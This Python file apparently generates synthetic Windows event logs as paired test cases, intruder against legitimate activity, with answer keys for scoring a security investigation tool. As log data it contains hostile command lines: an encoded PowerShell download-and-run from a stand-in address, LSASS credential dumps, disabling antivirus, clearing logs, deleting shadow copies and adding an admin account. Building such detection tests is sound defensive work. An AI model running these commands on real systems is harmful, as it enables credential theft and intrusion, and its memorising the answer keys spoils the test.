"""Invented cases whose answer is known, in twins: the same traces left by an intruder and by someone
or something with a right to be there. tools/measure_investigator.py puts the investigator to them.

Each case names the true explanation of each matter it raises. A twin with nothing in its records to
tell it from the other is there on purpose: the right answer is then "not settled", and an answer,
even a lucky one, is not what the records support. Hosts, accounts, addresses and files are made up."""

from __future__ import annotations

import base64
import random
from collections.abc import Callable
from dataclasses import dataclass, field
from typing import Any

from rule_samples import SEC, SYSMON, ev

Rows = list[dict[str, Any]]
T0 = 1_796_000_000_000  # a weekday morning
S, MIN, H, D = 1000, 60_000, 3_600_000, 86_400_000
SYS32 = "C:\\Windows\\System32\\"
CMD, PS = SYS32 + "cmd.exe", SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
OUTSIDE = "203.0.113."


@dataclass
class Case:
    name: str
    rows: Rows
    # the true explanation of each kind of matter
    truth: dict[str, str]
    mails: list[dict[str, Any]] = field(default_factory=list)
    settings: dict[str, Any] = field(default_factory=dict)


class Host:
    """One machine's logs."""

    def __init__(self, rng: random.Random, name: str, t: int = T0) -> None:
        self.rng, self.name, self.t0, self.rows, self.n = rng, name, t, [], 0
        self.user = f"CORP\\{rng.choice(['alice', 'bruno', 'chloe', 'denis', 'emma'])}{rng.randrange(100)}"

    def at(self, minutes: float) -> int:
        return self.t0 + int(minutes * MIN)

    def sec(self, m: float, eid: int, **data: Any) -> dict[str, Any]:
        self.rows.append(r := ev(eid, SEC, data, self.at(m), computer=self.name))
        return r

    def sysmon(self, m: float, eid: int, **data: Any) -> dict[str, Any]:
        self.rows.append(r := ev(eid, SYSMON, data, self.at(m), computer=self.name))
        return r

    def run(self, m: float, image: str, cmd: str, parent: tuple[str, str] | str = EXPLORER, user: str | None = None, logon: str = "0x5a5a5") -> tuple[str, str]:
        """A program started; what it gives back is the parent of what it starts."""
        self.n += 1
        guid = f"{{{self.rng.randrange(16**8):08x}-0000-0000-0000-{self.n:012x}}}"
        p, pg = parent if isinstance(parent, tuple) else (parent, "")
        self.sysmon(
            m,
            1,
            Image=image,
            CommandLine=cmd,
            ProcessGuid=guid,
            ParentProcessGuid=pg,
            ParentImage=p,
            User=user or self.user,
            LogonId=logon,
            ProcessId=1000 + self.n,
        )
        return image, guid

    def day(self) -> None:
        """What the machine writes around the clock, so that its logs cover the time."""
        for h in range(-30, 30):
            self.run(h * 60 + 7, SYS32 + "svchost.exe", "svchost.exe -k netsvcs", SYS32 + "services.exe", "NT AUTHORITY\\SYSTEM", "0x3e7")
            self.sec(h * 60 + 9, 4624, TargetUserName="SYSTEM", TargetDomainName="NT AUTHORITY", LogonType=5, TargetLogonId="0x3e7")

    def fail(self, m: float, user: str, ip: str, sub: str = "0xc000006a", kind: int = 3, **more: Any) -> None:
        self.sec(m, 4625, TargetUserName=user, TargetDomainName="CORP", IpAddress=ip, LogonType=kind, Status="0xc000006d", SubStatus=sub, **more)

    def ok(self, m: float, user: str, ip: str, kind: int = 3, logon: str = "0x77777") -> None:
        self.sec(m, 4624, TargetUserName=user, TargetDomainName="CORP", IpAddress=ip, LogonType=kind, TargetLogonId=logon)


def _enc(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


# ---------------------------------------------------------------------------
# failed logons
# ---------------------------------------------------------------------------
def spray(h: Host, r: random.Random) -> dict[str, str]:
    ip, names = OUTSIDE + str(r.randrange(200)), [f"user{r.randrange(900)}" for _ in range(25)]
    for i, n in enumerate(names):
        h.fail(i * r.uniform(0.1, 0.3), n, ip)
    return {"failed-logons": "guess", "password-found": "out"}


def spray_found(h: Host, r: random.Random) -> dict[str, str]:
    truth = spray(h, r)
    row = next(x for x in reversed(h.rows) if x.get("eventId") == 4625)
    h.ok(12, row["targetUser"], row["ipAddress"])
    return {**truth, "password-found": "in"}


def brute(h: Host, r: random.Random) -> dict[str, str]:
    ip = OUTSIDE + str(r.randrange(200))
    for i in range(r.randrange(90, 200)):
        h.fail(i * 0.02, "administrator", ip)
    return {"failed-logons": "guess", "password-found": "out"}


def slow_guess(h: Host, r: random.Random) -> dict[str, str]:
    ip, m = OUTSIDE + str(r.randrange(200)), 0.0
    for _ in range(40):
        m += r.uniform(3, 14)
        h.fail(m, "backup", ip)
    return {"failed-logons": "guess", "password-found": "out"}


def clock_guess(h: Host, r: random.Random) -> dict[str, str]:
    ip = OUTSIDE + str(r.randrange(200))
    for i in range(30):
        h.fail(i * 10 + r.uniform(0, 0.02), "backup", ip)
    return {"failed-logons": "guess", "password-found": "out"}


def few_guesses(h: Host, r: random.Random) -> dict[str, str]:
    """Someone who knows the owner's habits: a handful of tries, then in."""
    ip = OUTSIDE + str(r.randrange(200))
    for i in range(6):
        h.fail(i * 0.4, "chloe", ip, kind=10)
    h.ok(3, "chloe", ip, 10)
    return {"failed-logons": "guess", "password-found": "in"}


def name_guess(h: Host, r: random.Random) -> dict[str, str]:
    ip = OUTSIDE + str(r.randrange(200))
    for i, n in enumerate(["admin", "test", "scanner", "oracle", "sql", "guest1", "support"]):
        h.fail(i * 3, n, ip, "0xc0000064")
    return {"failed-logons": "guess", "password-found": "out"}


def stale_service(h: Host, r: random.Random) -> dict[str, str]:
    for i in range(12):
        h.fail(i * r.uniform(4, 6), "svc-backup", "-", kind=5, ProcessName=SYS32 + "services.exe")
    return {"failed-logons": "stale"}


def stale_phone(h: Host, r: random.Random) -> dict[str, str]:
    ip = f"10.4.2.{r.randrange(200)}"
    for i in range(6):
        h.ok(-900 + i * 100, "emma", ip)
    h.sec(-60, 4724, TargetUserName="emma", TargetDomainName="CORP", SubjectUserName="helpdesk")
    for i in range(40):
        h.fail(-50 + i * 15 + r.uniform(-1, 1), "emma", ip)
    return {"failed-logons": "stale"}


def stale_burst(h: Host, r: random.Random) -> dict[str, str]:
    """A badly written program that retries at once, and no record of the password change."""
    ip = f"10.4.3.{r.randrange(200)}"
    for i in range(80):
        h.fail(i * 0.03, "svc-print", ip)
    return {"failed-logons": "stale", "password-found": "out"}


def stale_clock(h: Host, r: random.Random) -> dict[str, str]:
    ip = f"10.4.3.{r.randrange(200)}"
    for i in range(30):
        h.fail(i * 10 + r.uniform(0, 0.02), "svc-scan", ip)
    return {"failed-logons": "stale", "password-found": "out"}


def typo(h: Host, r: random.Random) -> dict[str, str]:
    ip = f"10.4.4.{r.randrange(200)}"
    h.ok(-1440, "denis", ip)
    for i in range(r.randrange(5, 8)):
        h.fail(i * 0.3, "denis", ip)
    h.ok(3, "denis", ip)
    return {"failed-logons": "typo"}


def typo_new_place(h: Host, r: random.Random) -> dict[str, str]:
    ip = OUTSIDE + str(r.randrange(200))
    for i in range(6):
        h.fail(i * 0.4, "chloe", ip, kind=10)
    h.ok(3, "chloe", ip, 10)
    return {"failed-logons": "typo", "password-found": "in"}


def monday(h: Host, r: random.Random) -> dict[str, str]:
    """A terminal server on the morning everyone's password expired: many accounts, one address, no intruder."""
    names = [f"staff{r.randrange(900)}" for _ in range(6)]
    for i, n in enumerate(names):
        h.ok(-1440 - i, n, "10.4.5.5")
    for i, n in enumerate(names):
        h.fail(i * 1.1, n, "10.4.5.5")
        h.fail(i * 1.1 + 0.3, n, "10.4.5.5")
        h.ok(i * 1.1 + 0.7, n, "10.4.5.5")
    return {"failed-logons": "typo"}


# ---------------------------------------------------------------------------
# activity on a host, and how it started
# ---------------------------------------------------------------------------
def _look_around(h: Host, sh: tuple[str, str], logon: str = "0x5a5a5") -> None:
    for i, c in enumerate(["whoami /all", 'net group "domain admins" /domain', "nltest /domain_trusts", "net view /domain", "quser"]):
        h.run(1 + i * 0.4, SYS32 + c.split()[0] + ".exe", c, sh, logon=logon)


def admin_looks(h: Host, r: random.Random) -> dict[str, str]:
    _look_around(h, h.run(0, CMD, f'"{CMD}"'))
    return {"who": "staff"}


def intruder_looks(h: Host, r: random.Random) -> dict[str, str]:
    _look_around(h, h.run(0, CMD, f'"{CMD}"'))
    return {"who": "intruder"}


def admin_repairs(h: Host, r: random.Random) -> dict[str, str]:
    sh = h.run(0, PS, f'"{PS}"')
    h.run(1, PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true", sh)
    h.run(3, SYS32 + "wevtutil.exe", "wevtutil cl Application", sh)
    h.sec(4, 1102, SubjectUserName=h.user.split("\\")[1], SubjectDomainName="CORP")
    h.run(6, SYS32 + "net.exe", "net user tempadmin Pa55word! /add", sh)
    h.sec(6.05, 4720, TargetUserName="tempadmin", SubjectUserName=h.user.split("\\")[1])
    h.sec(6.2, 4732, TargetUserName="Administrators", MemberName="tempadmin", SubjectUserName=h.user.split("\\")[1], TargetSid="S-1-5-32-544")
    return {"who": "staff"}


def admin_media(h: Host, r: random.Random) -> dict[str, str]:
    """Installing a second domain controller from media."""
    h.run(1, SYS32 + "ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full c:\\ifm" q q', h.run(0, CMD, f'"{CMD}"'))
    return {"who": "staff"}


def admin_choco(h: Host, r: random.Random) -> dict[str, str]:
    h.run(
        1,
        PS,
        "powershell -NoProfile -ExecutionPolicy Bypass -Command \"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\"",
        h.run(0, CMD, f'"{CMD}"'),
    )
    return {"who": "staff"}


def admin_dump(h: Host, r: random.Random) -> dict[str, str]:
    """A dump of LSASS the vendor's support asked for: the same act as a theft, and rare."""
    h.run(1, "C:\\Tools\\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe C:\\Support\\case.dmp", h.run(0, CMD, f'"{CMD}"'))
    return {"who": "staff"}


def admin_cleans_disk(h: Host, r: random.Random) -> dict[str, str]:
    h.run(1, SYS32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet", h.run(0, CMD, f'"{CMD}"'))
    return {"who": "staff"}


def user_installs(h: Host, r: random.Random) -> dict[str, str]:
    exe = f"C:\\Users\\{h.user.split(chr(92))[1]}\\Downloads\\setup-{r.randrange(9)}.{r.randrange(9)}.exe"
    p = h.run(0, exe, f'"{exe}"', "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    tmp = f"C:\\Users\\{h.user.split(chr(92))[1]}\\AppData\\Local\\Temp\\is-{r.randrange(16**5):X}.tmp\\setup.tmp"
    h.run(0.2, tmp, f'"{tmp}" /SL5', p)
    return {"who": "staff"}


def update(h: Host, r: random.Random) -> dict[str, str]:
    p = h.run(
        0,
        "C:\\Windows\\servicing\\TrustedInstaller.exe",
        "C:\\Windows\\servicing\\TrustedInstaller.exe",
        SYS32 + "services.exe",
        "NT AUTHORITY\\SYSTEM",
        "0x3e7",
    )
    q = h.run(1, SYS32 + "bcdedit.exe", "bcdedit /set {default} recoveryenabled yes", p, "NT AUTHORITY\\SYSTEM", "0x3e7")
    h.run(
        1.2,
        SYS32 + "schtasks.exe",
        "schtasks /create /tn Microsoft\\Windows\\Servicing /tr rundll32.exe /sc onstart /ru SYSTEM",
        p,
        "NT AUTHORITY\\SYSTEM",
        "0x3e7",
    )
    h.run(1.4, SYS32 + "wevtutil.exe", "wevtutil im C:\\Windows\\WinSxS\\x.man", q, "NT AUTHORITY\\SYSTEM", "0x3e7")
    return {"who": "software"}


def deployment(h: Host, r: random.Random) -> dict[str, str]:
    """A management agent that runs an encoded script and installs a package."""
    p = h.run(0, "C:\\Windows\\CCM\\CcmExec.exe", "C:\\Windows\\CCM\\CcmExec.exe", SYS32 + "services.exe", "NT AUTHORITY\\SYSTEM", "0x3e7")
    q = h.run(
        1,
        PS,
        "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand "
        + _enc("Get-WmiObject Win32_Product | Out-File C:\\Windows\\Temp\\inv.txt"),
        p,
        "NT AUTHORITY\\SYSTEM",
        "0x3e7",
    )
    h.run(2, SYS32 + "whoami.exe", "whoami", q, "NT AUTHORITY\\SYSTEM", "0x3e7")
    return {"who": "software"}


def _steal(h: Host, m: float, sh: tuple[str, str], logon: str = "0x5a5a5") -> None:
    h.run(m, SYS32 + "rundll32.exe", f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {600 + h.n} C:\\Windows\\Temp\\x.bin full", sh, logon=logon)


def document(h: Host, r: random.Random) -> dict[str, str]:
    doc = f"Invoice_{r.randrange(9999)}.docm"
    who = h.user.split("\\")[1]
    word = h.run(0, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", f'WINWORD.EXE /n "C:\\Users\\{who}\\Downloads\\{doc}"')
    sh = h.run(0.5, PS, "powershell -nop -w hidden -enc " + _enc("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"), word)
    _steal(h, 6, sh)
    return {"who": "intruder", "start": "mail", "_file": doc, "_to": f"{who}@corp.example"}


def key(h: Host, r: random.Random) -> dict[str, str]:
    """The same document, off a USB key."""
    truth = document(h, r)
    return {"who": "intruder", "start": "opened", "_to": truth["_to"]}


def web(h: Host, r: random.Random) -> dict[str, str]:
    w = h.run(0, SYS32 + "inetsrv\\w3wp.exe", 'w3wp.exe -ap "Portal"', SYS32 + "svchost.exe", "IIS APPPOOL\\Portal", "0x9999")
    sh = h.run(1, CMD, "cmd.exe /c whoami && net user", w, "IIS APPPOOL\\Portal", "0x9999")
    h.run(1.1, SYS32 + "whoami.exe", "whoami", sh, "IIS APPPOOL\\Portal", "0x9999")
    return {"who": "intruder", "start": "web"}


def web_app(h: Host, r: random.Random) -> dict[str, str]:
    """An application that makes thumbnails by calling a command."""
    w = h.run(0, SYS32 + "inetsrv\\w3wp.exe", 'w3wp.exe -ap "Photos"', SYS32 + "svchost.exe", "IIS APPPOOL\\Photos", "0x9999")
    for i in range(4):
        h.run(1 + i, CMD, f"cmd.exe /c C:\\Apps\\Photos\\convert.exe in{i}.png out{i}.jpg", w, "IIS APPPOOL\\Photos", "0x9999")
    return {"who": "software"}


def rdp(h: Host, r: random.Random) -> dict[str, str]:
    ip, lid = OUTSIDE + str(r.randrange(200)), hex(r.randrange(0x10000, 0xFFFFF))
    h.ok(-1, h.user.split("\\")[1], ip, 10, lid)
    _steal(h, 3, h.run(1, CMD, f'"{CMD}"', logon=lid), lid)
    return {"who": "intruder", "start": "outside"}


def wmi(h: Host, r: random.Random) -> dict[str, str]:
    ip = f"10.9.9.{r.randrange(200)}"
    h.ok(0, h.user.split("\\")[1], ip, 3, "0x88888")
    p = h.run(0.02, SYS32 + "wbem\\WmiPrvSE.exe", "wmiprvse.exe -secured -Embedding", SYS32 + "svchost.exe", "NT AUTHORITY\\NETWORK SERVICE", "0x3e4")
    h.run(0.05, CMD, "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1796 2>&1", p, logon="0x88888")
    return {"who": "intruder", "start": "inside"}


def desk(h: Host, r: random.Random) -> dict[str, str]:
    """Someone at the keyboard of a machine left open."""
    h.ok(-30, h.user.split("\\")[1], "-", 2, "0x5a5a5")
    _steal(h, 2, h.run(0, CMD, f'"{CMD}"'))
    return {"who": "intruder", "start": "desk"}


def implant(h: Host, r: random.Random) -> dict[str, str]:
    """A service installed before the logs begin starts again."""
    p = h.run(0, "C:\\ProgramData\\Intel\\updsvc.exe", "C:\\ProgramData\\Intel\\updsvc.exe", SYS32 + "services.exe", "NT AUTHORITY\\SYSTEM", "0x3e7")
    _steal(h, 2, p, "0x3e7")
    return {"who": "intruder", "start": "before"}


BUILDERS: list[Callable[[Host, random.Random], dict[str, str]]] = [
    spray, spray_found, brute, slow_guess, clock_guess, few_guesses, name_guess, stale_service, stale_phone, stale_burst, stale_clock, typo, typo_new_place, monday,
    admin_looks, intruder_looks, admin_repairs, admin_media, admin_choco, admin_dump, admin_cleans_disk, user_installs, update, deployment, document, key, web, web_app,
    rdp, wmi, desk, implant,
]  # fmt: skip


def cases(seeds: range = range(1), logs: bool = True) -> list[Case]:
    """Every case once a seed, each on a host of its own."""
    out = []
    for seed in seeds:
        for i, build in enumerate(BUILDERS):
            r = random.Random(f"{seed}-{build.__name__}")
            h = Host(r, f"H{seed:02d}{i:02d}.corp.example", T0 + seed * 7 * D + r.randrange(6) * H)
            truth = build(h, r)
            if logs:
                h.day()
            mails = []
            if truth.get("_to"):
                name = truth.get("_file") or "minutes.pdf"
                mails = [
                    {
                        "id": 1,
                        "date": h.t0 - 2 * H,
                        "subject": "For you",
                        "fromAddr": "billing@vendor.example",
                        "to": [{"addr": truth["_to"]}],
                        "attachments": [{"name": name}],
                        "risk": 20,
                    }
                ]
            out.append(Case(f"{build.__name__}-{seed}", sorted(h.rows, key=lambda x: x["ts"]), {k: v for k, v in truth.items() if k[0] != "_"}, mails))
    return out
